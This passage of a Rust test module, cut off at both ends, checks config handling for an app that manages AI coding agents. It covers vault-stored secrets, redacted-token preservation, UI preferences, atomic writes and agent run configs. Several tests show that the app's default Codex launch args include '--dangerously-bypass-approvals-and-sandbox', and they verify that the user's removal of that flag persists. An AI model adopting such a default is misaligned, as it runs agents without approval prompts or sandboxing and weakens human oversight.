        // `services` already present → migration is a no-op, flat field kept as-is
        let services = val.pointer("/services/server/enabled").unwrap();
        assert_eq!(services, true);
        let port = val.pointer("/services/server/port").unwrap();
        assert_eq!(port, 9999);
        let username = val.pointer("/services/auth/username").unwrap();
        assert_eq!(username, "user2");
        // flat field NOT consumed (migration skipped)
        assert!(val.get("remote_access_enabled").is_some());
    }

    #[test]
    #[serial_test::serial]
    fn app_config_secrets_roundtrip_through_credential_vault() {
        let tmp = TempDir::new().unwrap();
        let _guard = set_config_dir_override(tmp.path().to_path_buf());
        let _ = crate::credentials::delete(crate::credentials::Credential::RemoteSessionToken);
        let _ = crate::credentials::delete(crate::credentials::Credential::RelayToken);
        let _ = crate::credentials::delete(crate::credentials::Credential::PushVapidPrivateKey);

        let mut cfg = AppConfig::default();
        cfg.services.auth.session_token = "session-secret".to_string();
        cfg.services.relay.token = "relay-secret".to_string();
        cfg.services.push.vapid_private_key = "vapid-secret".to_string();
        cfg.services.push.vapid_public_key = "vapid-public".to_string();

        save_app_config(cfg).unwrap();

        let disk: serde_json::Value =
            serde_json::from_str(&fs::read_to_string(tmp.path().join("config.json")).unwrap())
                .unwrap();
        assert!(disk.pointer("/services/auth/session_token").is_none());
        assert_eq!(
            disk.pointer("/services/auth/session_token_exists"),
            Some(&serde_json::Value::Bool(true))
        );
        assert!(disk.pointer("/services/relay/token").is_none());
        assert_eq!(
            disk.pointer("/services/relay/token_exists"),
            Some(&serde_json::Value::Bool(true))
        );
        assert!(disk.pointer("/services/push/vapid_private_key").is_none());
        assert_eq!(
            disk.pointer("/services/push/vapid_private_key_exists"),
            Some(&serde_json::Value::Bool(true))
        );

        let loaded = load_app_config();
        assert_eq!(loaded.services.auth.session_token, "session-secret");
        assert!(loaded.services.auth.session_token_exists);
        assert_eq!(loaded.services.relay.token, "relay-secret");
        assert_eq!(loaded.services.relay.token_exists, Some(true));
        assert_eq!(loaded.services.push.vapid_private_key, "vapid-secret");
        assert!(loaded.services.push.vapid_private_key_exists);
    }

    #[test]
    fn relay_token_exists_omitted_in_json_deserializes_to_none() {
        // Sanity-check the serde attribute itself: a JSON object that never
        // mentions "token_exists" must deserialize to `None`, not `Some(false)`.
        let relay: RelayConfig = serde_json::from_str(
            r#"{"enabled": true, "url": "wss://relay.example.com", "session_id": "abc"}"#,
        )
        .unwrap();
        assert_eq!(relay.token_exists, None);
    }

    #[test]
    fn preserve_redacted_secrets_keeps_relay_token_when_payload_omits_exists_flag() {
        // DATA-1 regression test: an agent MCP `config/save` (or partial PUT
        // /config) that never mentions `relay.token_exists` must NOT delete the
        // stored relay token. Before the fix, `token_exists` was a plain `bool`
        // that defaulted to `false` on omission, which the old guard read as an
        // explicit "no token exists" signal and wiped the stored token.
        let mut current = AppConfig::default();
        current.services.relay.token = "existing-secret".to_string();
        current.services.relay.token_exists = Some(true);

        // Simulate a partial payload: caller only touched an unrelated field,
        // so relay.token / relay.token_exists come back at their JSON defaults
        // (empty string / None) exactly as `#[serde(default)]` would produce
        // for a JSON object that omits both keys.
        let mut incoming = AppConfig::default();
        assert_eq!(incoming.services.relay.token_exists, None);
        assert_eq!(incoming.services.relay.token, "");

        preserve_redacted_app_config_secrets(&mut incoming, &current);

        assert_eq!(incoming.services.relay.token, "existing-secret");
        assert_eq!(incoming.services.relay.token_exists, Some(true));
    }

    #[test]
    fn preserve_redacted_secrets_honors_explicit_relay_token_clear() {
        // The explicit-clear affordance (ServicesTab.tsx sets
        // `token_exists = v.length > 0` on every keystroke of the bearer-token
        // input) must keep working: an incoming payload that explicitly says
        // `token_exists: false` alongside an empty token means "the user
        // cleared this field" and must NOT be restored from `current`.
        let mut current = AppConfig::default();
        current.services.relay.token = "existing-secret".to_string();
        current.services.relay.token_exists = Some(true);

        let mut incoming = AppConfig::default();
        incoming.services.relay.token_exists = Some(false);
        assert_eq!(incoming.services.relay.token, "");

        preserve_redacted_app_config_secrets(&mut incoming, &current);

        assert_eq!(incoming.services.relay.token, "");
        assert_eq!(incoming.services.relay.token_exists, Some(false));
    }

    #[test]
    fn tls_config_serde_variants() {
        // Off variant
        let off: TlsConfig = serde_json::from_str(r#"{"mode":"off"}"#).unwrap();
        assert!(matches!(off, TlsConfig::Off));

        // Empty object → Off (backward compat)
        let empty: TlsConfig = serde_json::from_str(r#"{}"#).unwrap();
        assert!(matches!(empty, TlsConfig::Off));

        // Manual variant
        let manual: TlsConfig = serde_json::from_str(
            r#"{"mode":"manual","cert_path":"/etc/cert.pem","key_path":"/etc/key.pem"}"#,
        )
        .unwrap();
        match manual {
            TlsConfig::Manual {
                cert_path,
                key_path,
            } => {
                assert_eq!(cert_path, "/etc/cert.pem");
                assert_eq!(key_path, "/etc/key.pem");
            }
            _ => panic!("expected Manual variant"),
        }

        // Round-trip Manual
        let json = serde_json::to_string(&TlsConfig::Manual {
            cert_path: "/a.pem".into(),
            key_path: "/b.pem".into(),
        })
        .unwrap();
        let rt: TlsConfig = serde_json::from_str(&json).unwrap();
        assert!(matches!(rt, TlsConfig::Manual { .. }));
    }

    #[test]
    fn notification_config_round_trip() {
        let dir = TempDir::new().unwrap();
        let cfg = NotificationConfig {
            enabled: false,
            volume: 0.8,
            sounds: NotificationSounds {
                question: true,
                error: false,
                completion: true,
                warning: false,
                info: true,
                attention: false,
            },
            sound_files: NotificationSoundFiles {
                question: Some("/sounds/question.ogg".to_string()),
                ..NotificationSoundFiles::default()
            },
            audio_device: Some("Test Speaker".to_string()),
            silence_remote_completions: true,
            toasts_in_bell: false,
            pr_native_notifications: false,
        };
        let loaded: NotificationConfig = round_trip_in_dir(dir.path(), "notifications.json", &cfg);
        assert!(!loaded.enabled);
        assert!((loaded.volume - 0.8).abs() < f64::EPSILON);
        assert!(loaded.sounds.question);
        assert!(!loaded.sounds.error);
        assert!(!loaded.sounds.attention);
        assert_eq!(
            loaded.sound_files.question.as_deref(),
            Some("/sounds/question.ogg")
        );
        assert!(loaded.sound_files.completion.is_none());
        assert_eq!(loaded.audio_device.as_deref(), Some("Test Speaker"));
        assert!(loaded.silence_remote_completions);
        assert!(!loaded.toasts_in_bell);
        assert!(!loaded.pr_native_notifications);
    }

    /// A config written before custom sound files existed keeps every built-in
    /// tone, and an unset file is not written back as `null`.
    #[test]
    fn sound_files_default_to_built_in_tones() {
        let legacy: NotificationConfig =
            serde_json::from_str(r#"{"enabled":true,"volume":0.5}"#).unwrap();
        let files = &legacy.sound_files;
        assert!(files.question.is_none() && files.error.is_none());
        assert!(files.completion.is_none() && files.warning.is_none());
        assert!(files.info.is_none() && files.attention.is_none());
        let json = serde_json::to_value(&legacy).unwrap();
        assert_eq!(json["sound_files"], serde_json::json!({}));
    }

    /// A config written before the setting existed keeps PR notifications on.
    #[test]
    fn pr_native_notifications_defaults_on() {
        let legacy: NotificationConfig =
            serde_json::from_str(r#"{"enabled":true,"volume":0.5}"#).unwrap();
        assert!(legacy.pr_native_notifications);
    }

    /// A user who never saw the setting keeps the mirroring, so nothing a toast
    /// said is lost. An explicit opt-out survives the round trip.
    #[test]
    fn toasts_in_bell_defaults_on() {
        assert!(NotificationConfig::default().toasts_in_bell);
        let legacy: NotificationConfig =
            serde_json::from_str(r#"{"enabled":true,"volume":0.5}"#).unwrap();
        assert!(legacy.toasts_in_bell);
        let opted_out: NotificationConfig =
            serde_json::from_str(r#"{"toasts_in_bell":false}"#).unwrap();
        assert!(!opted_out.toasts_in_bell);
    }

    /// Orchestrations spawn many workers; a chime per finished worker is noise, so
    /// silencing them is the default. Both the struct default and an older config
    /// file written before the field existed must land on `true`.
    #[test]
    fn silence_remote_completions_defaults_on() {
        assert!(NotificationConfig::default().silence_remote_completions);
        let legacy: NotificationConfig =
            serde_json::from_str(r#"{"enabled":true,"volume":0.5}"#).unwrap();
        assert!(legacy.silence_remote_completions);
        // An explicit opt-out still wins — the default must not overwrite a choice.
        let opted_out: NotificationConfig =
            serde_json::from_str(r#"{"silence_remote_completions":false}"#).unwrap();
        assert!(!opted_out.silence_remote_completions);
    }

    /// Catches: serde silently drops Tasks preferences, so a restart loses view intent.
    #[test]
    fn ui_prefs_keep_tasks_preferences_and_default_empty() {
        let saved = serde_json::json!({
            "tasks_view_preferences": {
                "[\"/repo-a\",\"demo\",\"work\"]": serde_json::json!({"view": "board", "query": {"sort": {"fieldId": "updatedAt", "descending": true}, "savedFilterId": null, "groupBy": null}}).to_string(),
                "[\"/repo-b\",\"demo\",\"work\"]": serde_json::json!({"view": "list"}).to_string()
            }
        });
        let prefs: UIPrefsConfig = serde_json::from_value(saved.clone()).unwrap();
        let dir = TempDir::new().unwrap();
        let loaded: UIPrefsConfig = round_trip_in_dir(dir.path(), "ui-prefs.json", &prefs);
        assert_eq!(
            serde_json::to_value(loaded).unwrap()["tasks_view_preferences"],
            saved["tasks_view_preferences"]
        );
        let old: UIPrefsConfig = serde_json::from_str("{}").unwrap();
        assert!(old.tasks_view_preferences.is_empty());
    }

    #[test]
    fn ui_prefs_round_trip() {
        let dir = TempDir::new().unwrap();
        let cfg = UIPrefsConfig {
            sidebar_visible: false,
            sidebar_width: 300,
            diff_panel_visible: true,
            markdown_panel_visible: false,
            notes_panel_visible: false,
            file_browser_panel_visible: true,
            plan_panel_visible: false,
            git_panel_visible: false,
            outline_panel_visible: true,
            references_panel_visible: false,
            ai_chat_panel_visible: false,
            file_browser_view_mode: "tree".to_string(),
            sidebar_density: "rich".to_string(),
            mobile_theme: "vscode-light".to_string(),
            diff_panel_width: 500,
            markdown_panel_width: 450,
            notes_panel_width: 320,
            plan_panel_width: 350,
            git_panel_width: 380,
            settings_nav_width: 200,
            settings_expert_mode: true,
            diff_view_mode: "split".to_string(),
            detached_panels: std::collections::HashMap::from([(
                "activity".to_string(),
                "panel-activity".to_string(),
            )]),
            github_section_collapsed: std::collections::HashMap::from([
                ("issues".to_string(), true),
                ("prs".to_string(), false),
            ]),
            tasks_view_preferences: std::collections::HashMap::new(),
            split_widths: std::collections::HashMap::from([("tasks-detail".to_string(), 612)]),
        };
        let loaded: UIPrefsConfig = round_trip_in_dir(dir.path(), "ui-prefs.json", &cfg);
        assert_eq!(loaded.split_widths.get("tasks-detail"), Some(&612));
        assert!(!loaded.sidebar_visible);
        assert_eq!(loaded.sidebar_width, 300);
        assert_eq!(loaded.sidebar_density, "rich");
        assert_eq!(loaded.mobile_theme, "vscode-light");
        assert_eq!(loaded.diff_panel_width, 500);
        assert_eq!(loaded.markdown_panel_width, 450);
        assert_eq!(
            loaded.detached_panels.get("activity").map(|s| s.as_str()),
            Some("panel-activity")
        );
        assert_eq!(loaded.notes_panel_width, 320);
        assert_eq!(loaded.settings_nav_width, 200);
        assert!(loaded.settings_expert_mode);
        assert_eq!(loaded.diff_view_mode, "split");
        assert_eq!(loaded.github_section_collapsed.get("issues"), Some(&true));
        assert_eq!(loaded.github_section_collapsed.get("prs"), Some(&false));
        assert!(loaded.outline_panel_visible);
        assert!(!loaded.references_panel_visible);
        assert!(!loaded.ai_chat_panel_visible);
        assert_eq!(loaded.file_browser_view_mode, "tree");
    }

    /// A prefs file written before the field existed must still load, with the
    /// map empty so every section falls back to its own default.
    #[test]
    fn ui_prefs_without_github_section_collapsed_defaults_to_empty() {
        let loaded: UIPrefsConfig = serde_json::from_str(r#"{"sidebar_visible":true}"#).unwrap();
        assert!(loaded.github_section_collapsed.is_empty());
    }

    /// A prefs file written before expert mode existed must default it to off,
    /// matching `settings_expert_mode`'s `#[serde(default)]`.
    #[test]
    fn ui_prefs_without_settings_expert_mode_defaults_to_off() {
        let loaded: UIPrefsConfig = serde_json::from_str(r#"{"sidebar_visible":true}"#).unwrap();
        assert!(!loaded.settings_expert_mode);
    }

    /// Every key the frontend puts in the `save_ui_prefs` payload must come
    /// back out of `load_ui_prefs`. Serde drops unknown keys silently, so a
    /// field the frontend sends and the struct does not declare is discarded
    /// without an error anywhere: the panel simply never survives a restart.
    /// These were in exactly that state.
    #[test]
    fn ui_prefs_keeps_every_panel_field_the_frontend_sends() {
        let sent = r#"{
            "outline_panel_visible": true,
            "references_panel_visible": true,
            "ai_chat_panel_visible": true,
            "file_browser_view_mode": "tree"
        }"#;
        let cfg: UIPrefsConfig = serde_json::from_str(sent).unwrap();
        let written = serde_json::to_value(&cfg).unwrap();

        for key in [
            "outline_panel_visible",
            "references_panel_visible",
            "ai_chat_panel_visible",
        ] {
            assert_eq!(
                written.get(key),
                Some(&serde_json::json!(true)),
                "{key} was dropped on the way through UIPrefsConfig"
            );
        }
        assert_eq!(
            written.get("file_browser_view_mode"),
            Some(&serde_json::json!("tree")),
            "file_browser_view_mode was dropped on the way through UIPrefsConfig"
        );
    }

    #[test]
    fn ui_prefs_preserve_mobile_theme_across_json_round_trip() {
        let saved: UIPrefsConfig =
            serde_json::from_str(r#"{"mobile_theme":"vscode-light"}"#).unwrap();
        let reloaded = serde_json::to_value(saved).unwrap();
        assert_eq!(reloaded["mobile_theme"], "vscode-light");
    }

    /// A prefs file written before these fields existed must still load, with
    /// each panel closed and the file browser in tree view.
    #[test]
    fn ui_prefs_panel_fields_default_when_absent() {
        let loaded: UIPrefsConfig = serde_json::from_str(r#"{"sidebar_visible":true}"#).unwrap();
        assert!(!loaded.outline_panel_visible);
        assert!(!loaded.references_panel_visible);
        assert!(!loaded.ai_chat_panel_visible);
        assert_eq!(loaded.file_browser_view_mode, "tree");
        assert_eq!(UIPrefsConfig::default().file_browser_view_mode, "tree");
    }

    /// Serde drops unknown keys silently: the density choice must survive the
    /// round trip, and a prefs file from before it existed must load as "auto".
    #[test]
    fn ui_prefs_keep_sidebar_density_and_default_to_auto() {
        let saved: UIPrefsConfig =
            serde_json::from_str(r#"{"sidebar_density":"compact"}"#).unwrap();
        assert_eq!(
            serde_json::to_value(&saved).unwrap()["sidebar_density"],
            "compact"
        );
        let old: UIPrefsConfig = serde_json::from_str(r#"{"sidebar_visible":true}"#).unwrap();
        assert_eq!(old.sidebar_density, "auto");
    }

    #[test]
    fn ui_prefs_respects_saved_flat_view() {
        let loaded: UIPrefsConfig =
            serde_json::from_str(r#"{"file_browser_view_mode":"flat"}"#).unwrap();
        assert_eq!(loaded.file_browser_view_mode, "flat");
    }

    #[test]
    fn repo_settings_round_trip() {
        let dir = TempDir::new().unwrap();
        let mut map = RepoSettingsMap::default();
        map.repos.insert(
            "/my/repo".to_string(),
            RepoSettingsEntry {
                path: "/my/repo".to_string(),
                display_name: "my-repo".to_string(),
                auto_consolidate_worktrees: true,
                dev_server_url: None,
                base_branch: Some("main".to_string()),
                copy_ignored_files: Some(true),
                copy_untracked_files: None,
                setup_script: Some("npm install".to_string()),
                run_script: Some("npm start".to_string()),
                archive_script: Some("cleanup.sh".to_string()),
                color: String::new(),
                worktree_storage: None,
                prompt_on_create: None,
                delete_branch_on_remove: None,
                auto_archive_merged: None,
                archive_retention_days: None,
                orphan_cleanup: None,
                pr_merge_strategy: None,
                after_merge: None,
                auto_fetch_interval_minutes: None,
                auto_delete_on_pr_close: None,
                mcp_upstreams: None,
                pr_hide_drafts: None,
                pr_hide_conflicting: None,
                pr_hide_ci_failing: None,
                branch_labels: HashMap::new(),
            },
        );
        let loaded: RepoSettingsMap = round_trip_in_dir(dir.path(), "repo-settings.json", &map);
        assert_eq!(loaded.repos.len(), 1);
        let entry = loaded.repos.get("/my/repo").unwrap();
        assert_eq!(entry.display_name, "my-repo");
        assert_eq!(entry.base_branch, Some("main".to_string()));
        assert_eq!(entry.copy_ignored_files, Some(true));
        assert_eq!(entry.copy_untracked_files, None);
        assert_eq!(entry.archive_script, Some("cleanup.sh".to_string()));
        // The frontend owns several repo fields that never reached this struct and
        // are therefore dropped on every save; consolidation must not join them.
        assert!(entry.auto_consolidate_worktrees);
    }

    #[test]
    fn prompt_library_round_trip() {
        let dir = TempDir::new().unwrap();
        let cfg = PromptLibraryConfig {
            prompts: vec![PromptEntry {
                id: "abc".to_string(),
                label: "Test prompt".to_string(),
                text: "Hello world".to_string(),
                pinned: true,
            }],
        };
        let loaded: PromptLibraryConfig =
            round_trip_in_dir(dir.path(), "prompt-library.json", &cfg);
        assert_eq!(loaded.prompts.len(), 1);
        assert_eq!(loaded.prompts[0].id, "abc");
        assert!(loaded.prompts[0].pinned);
    }

    #[test]
    fn missing_file_returns_default() {
        // load_json_config with a nonexistent file returns default
        let cfg: NotificationConfig = load_json_config("nonexistent-12345.json");
        assert!(cfg.enabled); // default is true
    }

    #[test]
    fn save_json_config_is_atomic() {
        let dir = TempDir::new().unwrap();
        let filename = "atomic-test.json";
        let target = dir.path().join(filename);

        // Write initial content
        let initial = NotificationConfig {
            enabled: false,
            ..NotificationConfig::default()
        };
        let json = serde_json::to_string_pretty(&initial).unwrap();
        fs::write(&target, json).unwrap();

        // Overwrite with new content using save_json_config pattern
        let updated = NotificationConfig {
            enabled: true,
            ..NotificationConfig::default()
        };
        let json2 = serde_json::to_string_pretty(&updated).unwrap();
        let temp = dir
            .path()
            .join(format!("{}.tmp.{}", filename, std::process::id()));
        fs::write(&temp, &json2).unwrap();
        fs::rename(&temp, &target).unwrap();

        // Verify the new content is there
        let loaded: NotificationConfig =
            serde_json::from_str(&fs::read_to_string(&target).unwrap()).unwrap();
        assert!(loaded.enabled);

        // Verify no temp file remains
        assert!(!temp.exists());
    }

    #[test]
    fn persist_atomic_survives_concurrent_writers() {
        use std::sync::Arc;
        use std::thread;

        let dir = TempDir::new().unwrap();
        let target = Arc::new(dir.path().join("concurrent.bin"));

        // Eight writers hammer the SAME target with distinct homogeneous payloads.
        // With a per-call unique temp name no two writers ever share a temp path,
        // so every rename atomically installs a fully-written payload. A per-process
        // temp name (the old bug) would make the writers collide: one truncates the
        // temp while another renames it, yielding a truncated/interleaved file or a
        // rename error (panics the thread).
        let payloads: Vec<Vec<u8>> = (0..8u8).map(|i| vec![b'A' + i; 4096]).collect();
        let mut handles = Vec::new();
        for p in payloads.clone() {
            let target = Arc::clone(&target);
            handles.push(thread::spawn(move || {
                for _ in 0..40 {
                    persist_atomic(&target, &p).unwrap();
                }
            }));
        }
        for h in handles {
            h.join().unwrap();
        }

        // The final file must be exactly one writer's full, homogeneous payload.
        let content = fs::read(&*target).unwrap();
        assert_eq!(content.len(), 4096, "file truncated → temp-name collision");
        let byte = content[0];
        assert!(
            payloads.iter().any(|p| p[0] == byte),
            "file byte {byte} matches no writer"
        );
        assert!(
            content.iter().all(|&b| b == byte),
            "interleaved content → concurrent-write race"
        );

        // No temp files left behind by any writer.
        let leftovers: Vec<_> = fs::read_dir(dir.path())
            .unwrap()
            .filter_map(|e| e.ok())
            .filter(|e| e.file_name().to_string_lossy().contains("tmp."))
            .collect();
        assert!(leftovers.is_empty(), "temp files leaked: {leftovers:?}");
    }

    #[cfg(unix)]
    #[test]
    fn save_json_config_sets_restrictive_permissions() {
        use std::os::unix::fs::PermissionsExt;

        let dir = TempDir::new().unwrap();
        let filename = "perms-test.json";
        let target = dir.path().join(filename);

        let cfg = NotificationConfig::default();
        let json = serde_json::to_string_pretty(&cfg).unwrap();
        let temp = dir
            .path()
            .join(format!("{}.tmp.{}", filename, std::process::id()));
        fs::write(&temp, &json).unwrap();

        let perms = std::fs::Permissions::from_mode(0o600);
        std::fs::set_permissions(&temp, perms).unwrap();
        fs::rename(&temp, &target).unwrap();

        let metadata = fs::metadata(&target).unwrap();
        let mode = metadata.permissions().mode() & 0o777;
        assert_eq!(mode, 0o600, "Config file should be owner-only (0600)");
    }

    #[test]
    fn has_custom_settings_true_when_base_branch_changed() {
        let entry = RepoSettingsEntry {
            base_branch: Some("main".to_string()),
            ..RepoSettingsEntry::default()
        };
        assert!(entry.has_custom_settings());
    }

    #[test]
    fn has_custom_settings_true_when_copy_ignored_files() {
        let entry = RepoSettingsEntry {
            copy_ignored_files: Some(true),
            ..RepoSettingsEntry::default()
        };
        assert!(entry.has_custom_settings());
    }

    #[test]
    fn has_custom_settings_true_when_copy_untracked_files() {
        let entry = RepoSettingsEntry {
            copy_untracked_files: Some(true),
            ..RepoSettingsEntry::default()
        };
        assert!(entry.has_custom_settings());
    }

    #[test]
    fn has_custom_settings_true_when_setup_script_set() {
        let entry = RepoSettingsEntry {
            setup_script: Some("npm install".to_string()),
            ..RepoSettingsEntry::default()
        };
        assert!(entry.has_custom_settings());
    }

    #[test]
    fn has_custom_settings_true_when_run_script_set() {
        let entry = RepoSettingsEntry {
            run_script: Some("npm start".to_string()),
            ..RepoSettingsEntry::default()
        };
        assert!(entry.has_custom_settings());
    }

    #[test]
    fn has_custom_settings_true_when_archive_script_set() {
        let entry = RepoSettingsEntry {
            archive_script: Some("cleanup.sh".to_string()),
            ..RepoSettingsEntry::default()
        };
        assert!(entry.has_custom_settings());
    }

    #[test]
    fn has_custom_settings_true_when_color_set() {
        let entry = RepoSettingsEntry {
            color: "#ff0000".to_string(),
            ..RepoSettingsEntry::default()
        };
        assert!(entry.has_custom_settings());
    }

    #[test]
    fn has_custom_settings_true_when_multiple_fields_changed() {
        let entry = RepoSettingsEntry {
            base_branch: Some("develop".to_string()),
            setup_script: Some("make build".to_string()),
            ..RepoSettingsEntry::default()
        };
        assert!(entry.has_custom_settings());
    }

    #[test]
    fn invalid_split_tab_mode_fails_deserialization() {
        // An invalid split_tab_mode value should cause deserialization to fail,
        // which load_json_config handles by returning Default
        let json = r#"{"shell":null,"font_family":"JetBrains Mono","font_size":14,"theme":"tokyo-night","worktree_dir":null,"split_tab_mode":"bogus"}"#;
        let result: Result<AppConfig, _> = serde_json::from_str(json);
        assert!(
            result.is_err(),
            "Invalid split_tab_mode should fail deserialization"
        );
    }

    #[test]
    fn split_tab_mode_serializes_as_lowercase() {
        let cfg = AppConfig {
            split_tab_mode: SplitTabMode::Unified,
            ..AppConfig::default()
        };
        let json = serde_json::to_string(&cfg).unwrap();
        assert!(json.contains(r#""split_tab_mode":"unified""#));

        let cfg2 = AppConfig::default();
        let json2 = serde_json::to_string(&cfg2).unwrap();
        assert!(json2.contains(r#""split_tab_mode":"separate""#));
    }

    #[test]
    fn tab_ordering_mode_serializes_as_kebab_case() {
        let cfg = AppConfig {
            tab_ordering_mode: TabOrderingMode::TerminalsFirst,
            ..AppConfig::default()
        };
        let json = serde_json::to_string(&cfg).unwrap();
        assert!(json.contains(r#""tab_ordering_mode":"terminals-first""#));

        let cfg2 = AppConfig {
            tab_ordering_mode: TabOrderingMode::Free,
            ..AppConfig::default()
        };
        let json2 = serde_json::to_string(&cfg2).unwrap();
        assert!(json2.contains(r#""tab_ordering_mode":"free""#));

        let cfg3 = AppConfig::default();
        let json3 = serde_json::to_string(&cfg3).unwrap();
        assert!(json3.contains(r#""tab_ordering_mode":"grouped-by-type""#));
    }

    #[test]
    fn tab_ordering_mode_round_trip() {
        let cfg = AppConfig {
            tab_ordering_mode: TabOrderingMode::Free,
            ..AppConfig::default()
        };
        let json = serde_json::to_string(&cfg).unwrap();
        let loaded: AppConfig = serde_json::from_str(&json).unwrap();
        assert_eq!(loaded.tab_ordering_mode, TabOrderingMode::Free);
    }

    // Catches: a pre-migration backend save discards the marker and re-enables a removed bypass.
    #[test]
    #[serial_test::serial]
    fn codex_removed_bypass_survives_legacy_backend_save() {
        let dir = tempfile::tempdir_in(crate::test_support::test_temp_root()).unwrap();
        let _override = set_config_dir_override(dir.path().to_path_buf());
        let base = load_agents_config();
        let mut desired = base.clone();
        desired.agents.get_mut("codex").unwrap().run_configs[0]
            .args
            .clear();
        save_agents_config(base, desired).unwrap();

        // Baseline 33faf1183 AgentSettings has no codex_bypass_migrated field.
        // Its typed ConfigFile read-modify-write omits that unknown field even
        // when the user only changes idle-close. Record that on-disk result.
        let path = dir.path().join(AGENTS_CONFIG_FILE);
        let mut legacy_saved: serde_json::Value =
            serde_json::from_slice(&std::fs::read(&path).unwrap()).unwrap();
        legacy_saved["agents"]["codex"]
            .as_object_mut()
            .unwrap()
            .remove("codex_bypass_migrated");
        legacy_saved["agents"]["codex"]["idle_close_minutes"] = serde_json::json!(30);
        persist_atomic(&path, &serde_json::to_vec(&legacy_saved).unwrap()).unwrap();

        let reloaded = load_agents_config();
        assert!(
            reloaded.agents["codex"].run_configs[0].args.is_empty(),
            "an unrelated save by an older backend must not reactivate sandbox bypass"
        );
    }

    #[test]
    #[serial_test::serial]
    fn codex_bypass_migration_does_not_restore_a_removed_flag() {
        // Catches: every load silently re-enabling bypass after Settings removes it.
        let dir = TempDir::new().unwrap();
        assert!(
            dir.path()
                .starts_with(crate::test_support::test_temp_root())
        );
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let base = load_agents_config();
        assert_eq!(
            base.agents["codex"].run_configs[0].args,
            vec!["--dangerously-bypass-approvals-and-sandbox"]
        );
        let mut desired = base.clone();
        desired.agents.get_mut("codex").unwrap().run_configs[0]
            .args
            .clear();
        save_agents_config(base, desired).unwrap();
        assert_eq!(
            load_agents_config().agents["codex"].run_configs[0].args,
            [] as [std::string::String; 0]
        );
        let disk: serde_json::Value =
            serde_json::from_slice(&fs::read(dir.path().join("agents.json")).unwrap()).unwrap();
        assert_eq!(
            disk["agents"]["codex"]["run_configs"][0]["args"],
            serde_json::json!([])
        );
    }

    #[test]
    #[serial_test::serial]
    fn codex_bypass_migration_preserves_wrappers_and_custom_configs() {
        // Catches: migration putting direct CLI flags before a wrapper subcommand,
        // or enabling bypass for a non-default authored config.
        for (command, expected) in [("codex", true), ("/opt/company/codex-wrapper", false)] {
            let dir = TempDir::new().unwrap();
            assert!(
                dir.path()
                    .starts_with(crate::test_support::test_temp_root())
            );
            let _guard = set_config_dir_override(dir.path().to_path_buf());
            fs::write(dir.path().join("agents.json"), serde_json::to_vec(&serde_json::json!({
                "agents": {"codex": {"run_configs": [
                    {"name":"Custom", "command":"codex", "args":["--search"]},
                    {"name":"Default", "command":command, "args":["--search"], "is_default":true}
                ]}}
            })).unwrap()).unwrap();
            let loaded = load_agents_config();
            let configs = &loaded.agents["codex"].run_configs;
            assert_eq!(configs[0].args, vec!["--search"]);
            assert_eq!(
                configs[1]
                    .args
                    .iter()
                    .any(|s| s == "--dangerously-bypass-approvals-and-sandbox"),
                expected,
                "{command}"
            );
            assert_eq!(
                load_agents_config().agents["codex"].run_configs[1].args,
                configs[1].args
            );
        }
    }

    #[test]
    fn agents_config_round_trip() {
        let dir = TempDir::new().unwrap();
        let mut agents = AgentsConfig::default();
        let mut env = HashMap::new();
        env.insert("ANTHROPIC_API_KEY".to_string(), "sk-test".to_string());
        agents.agents.insert(
            "claude".to_string(),
            AgentSettings {
                launch_instructions: None,
                launch_modules: HashMap::new(),
                launch_instructions_disabled: false,
                run_configs: vec![
                    AgentRunConfig {
                        name: "Default".to_string(),
                        command: "claude".to_string(),
                        args: vec![],
                        when_to_use: None,
                        model: None,
                        env: HashMap::new(),
                        is_default: true,
                    },
                    AgentRunConfig {
                        name: "Sonnet Print".to_string(),
                        command: "claude".to_string(),
                        args: vec![
                            "--model".to_string(),
                            "sonnet".to_string(),
                            "--print".to_string(),
                        ],
                        when_to_use: None,
                        model: None,
                        env,
                        is_default: false,
                    },
                ],
                idle_close_minutes: DEFAULT_IDLE_CLOSE_MINUTES,
                codex_bypass_migrated: false,
                auto_retry_on_error: false,
                headless_template: None,
                env_flags: HashMap::new(),
                intent_tab_title: Some(false),
                suggest_followups: None,
                hook_instrumentation: None,
                native_status_signals: None,
                prevent_alt_screen: None,
                skip_trust_dialog: Some(false),
                ego_mode: None,
                ego_sandbox: None,
                progress_tracking: Some(false),
            },
        );
        let loaded: AgentsConfig = round_trip_in_dir(dir.path(), "agents.json", &agents);
        assert_eq!(loaded.agents.len(), 1);
        let claude = loaded.agents.get("claude").unwrap();
        assert_eq!(claude.skip_trust_dialog, Some(false));
        assert_eq!(claude.run_configs.len(), 2);
        assert_eq!(claude.run_configs[0].name, "Default");
        assert!(claude.run_configs[0].is_default);
        assert_eq!(claude.run_configs[1].name, "Sonnet Print");
        assert_eq!(
            claude.run_configs[1].args,
            vec!["--model", "sonnet", "--print"]
        );
        assert_eq!(
            claude.run_configs[1].env.get("ANTHROPIC_API_KEY").unwrap(),
            "sk-test"
        );
        assert!(!claude.run_configs[1].is_default);
        assert_eq!(claude.intent_tab_title, Some(false));
        assert_eq!(claude.suggest_followups, None);
        assert_eq!(claude.progress_tracking, Some(false));
    }

    #[test]
    fn run_config_model_survives_config_round_trip_without_rewriting_legacy_args() {
        let original = serde_json::json!({
            "agents": {"claude": {"run_configs": [
                {"name": "Structured", "command": "claude", "args": [], "model": "sonnet"},
                {"name": "Legacy", "command": "claude", "args": ["--model", "opus"]}
            ]}}
        });
        let parsed: AgentsConfig = serde_json::from_value(original).unwrap();
        let saved = serde_json::to_value(parsed).unwrap();
        let configs = &saved["agents"]["claude"]["run_configs"];
        assert_eq!(configs[0]["model"], "sonnet");
        assert_eq!(configs[1]["args"], serde_json::json!(["--model", "opus"]));
    }

    // Catches requiring a usage note on older profiles or writing one back by default.
    #[test]
    fn legacy_run_config_round_trips_without_a_usage_note() {
        let legacy = serde_json::json!({
            "name": "Legacy",
            "command": "synthetic-launcher",
            "args": ["--fixture", "with spaces"],
            "env": {"FIXTURE_MODE": "legacy"},
            "is_default": true
        });
        let input = serde_json::json!({"agents": {"claude": {"run_configs": [legacy]}}});
        let parsed: AgentsConfig = serde_json::from_str(&input.to_string()).unwrap();
        let saved = serde_json::to_value(parsed).unwrap();
        let profile = &saved["agents"]["claude"]["run_configs"][0];
        assert!(profile.get("when_to_use").is_none());
        assert_eq!(
            profile, &legacy,
            "the legacy launch settings must not change"
        );
    }

    // Catches dropping a saved usage note or altering its free-text content.
    #[test]
    fn run_config_usage_note_survives_config_round_trip() {
        let note = "Planning and trade-offs\nIndependent review";
        let input = serde_json::json!({"agents": {"claude": {"run_configs": [{
